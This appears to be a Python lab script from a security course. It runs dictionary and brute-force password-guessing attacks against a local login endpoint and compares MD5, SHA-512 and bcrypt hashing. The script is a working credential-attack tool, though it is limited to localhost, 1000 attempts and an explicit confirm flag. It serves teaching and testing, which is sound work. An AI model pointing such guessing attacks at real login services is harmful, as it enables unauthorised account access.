"""
Task 4 Lab — Attack Simulator
Sends dictionary / brute-force attempts to localhost:8000.
Safety limits: localhost only, max 1000 attempts per run, lab accounts only.
"""
import time
import itertools
import string
import requests
import argparse
from storage import save_run

TARGET = "http://127.0.0.1:8000/login"
MAX_ATTEMPTS = 1000  # hard ceiling


def _try(username: str, password: str, hash_type: str) -> bool:
    try:
        r = requests.post(TARGET, json={
            "username": username,
            "password": password,
            "hash_type": hash_type
        }, timeout=5)
        return r.json().get("authenticated", False)
    except Exception:
        return False


def dictionary_attack(wordlist_path: str, username: str, hash_type: str):
    print(f"\n[DICT] Starting dictionary attack on '{username}' using {hash_type.upper()} hashing")
    print(f"[DICT] Wordlist: {wordlist_path}")
    print(f"[DICT] Target:   {TARGET}\n")

    with open(wordlist_path, encoding="utf-8", errors="ignore") as f:
        words = [line.strip() for line in f if line.strip()][:MAX_ATTEMPTS]

    start = time.time()
    attempts = 0
    cracked = None

    for pw in words:
        attempts += 1
        ok = _try(username, pw, hash_type)
        status_sym = "✓" if ok else "✗"
        print(f"  [{attempts:>4}] {status_sym} {pw:<20} → {'FOUND!' if ok else 'nope'}")
        if ok:
            cracked = pw
            print(f"\n  [+] PASSWORD FOUND: {pw}")
            break

    elapsed = time.time() - start
    status = "cracked" if cracked else "not_found"
    save_run("dictionary", hash_type, attempts, 1 if cracked else 0, elapsed, cracked, status)

    print(f"\n[DICT] Done — {attempts} attempts in {elapsed:.2f}s | Result: {status}")
    if cracked:
        print(f"[DICT] Cracked password: {cracked}")
    return cracked


def brute_force_attack(username: str, hash_type: str, max_len: int = 4,
                        charset: str = "abcdefghijklmnopqrstuvwxyz0123456789"):
    print(f"\n[BRUTE] Starting brute-force attack on '{username}' using {hash_type.upper()}")
    print(f"[BRUTE] Charset: {charset[:10]}... | Max length: {max_len}")
    print(f"[BRUTE] Target:  {TARGET}\n")

    start = time.time()
    attempts = 0
    cracked = None

    for length in range(1, max_len + 1):
        if attempts >= MAX_ATTEMPTS:
            break
        for combo in itertools.product(charset, repeat=length):
            if attempts >= MAX_ATTEMPTS:
                break
            pw = "".join(combo)
            attempts += 1
            ok = _try(username, pw, hash_type)
            if attempts % 50 == 0 or ok:
                print(f"  [{attempts:>4}] Testing: {pw:<10} {'<-- FOUND!' if ok else ''}")
            if ok:
                cracked = pw
                print(f"\n  [+] PASSWORD FOUND: {pw}")
                break
        if cracked:
            break

    elapsed = time.time() - start
    status = "cracked" if cracked else "not_found"
    save_run("brute_force", hash_type, attempts, 1 if cracked else 0, elapsed, cracked, status)

    print(f"\n[BRUTE] Done — {attempts} attempts in {elapsed:.2f}s | Result: {status}")
    if cracked:
        print(f"[BRUTE] Cracked password: {cracked}")
    return cracked


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="Task 4 Lab Attacker — localhost only")
    parser.add_argument("--mode", choices=["dictionary", "brute_force"], required=True)
    parser.add_argument("--hash", choices=["md5", "sha512", "bcrypt"], default="md5")
    parser.add_argument("--user", default="labuser")
    parser.add_argument("--wordlist", default="wordlists/top1000.txt")
    parser.add_argument("--maxlen", type=int, default=3)
    parser.add_argument("--confirm", action="store_true", help="Required to run")
    args = parser.parse_args()

    if not args.confirm:
        print("Add --confirm to run. This tool only targets localhost lab accounts.")
        exit(1)

    # Safety: only localhost
    assert "127.0.0.1" in TARGET or "localhost" in TARGET, "Target must be localhost"

    if args.mode == "dictionary":
        dictionary_attack(args.wordlist, args.user, args.hash)
    else:
        brute_force_attack(args.user, args.hash, args.maxlen)
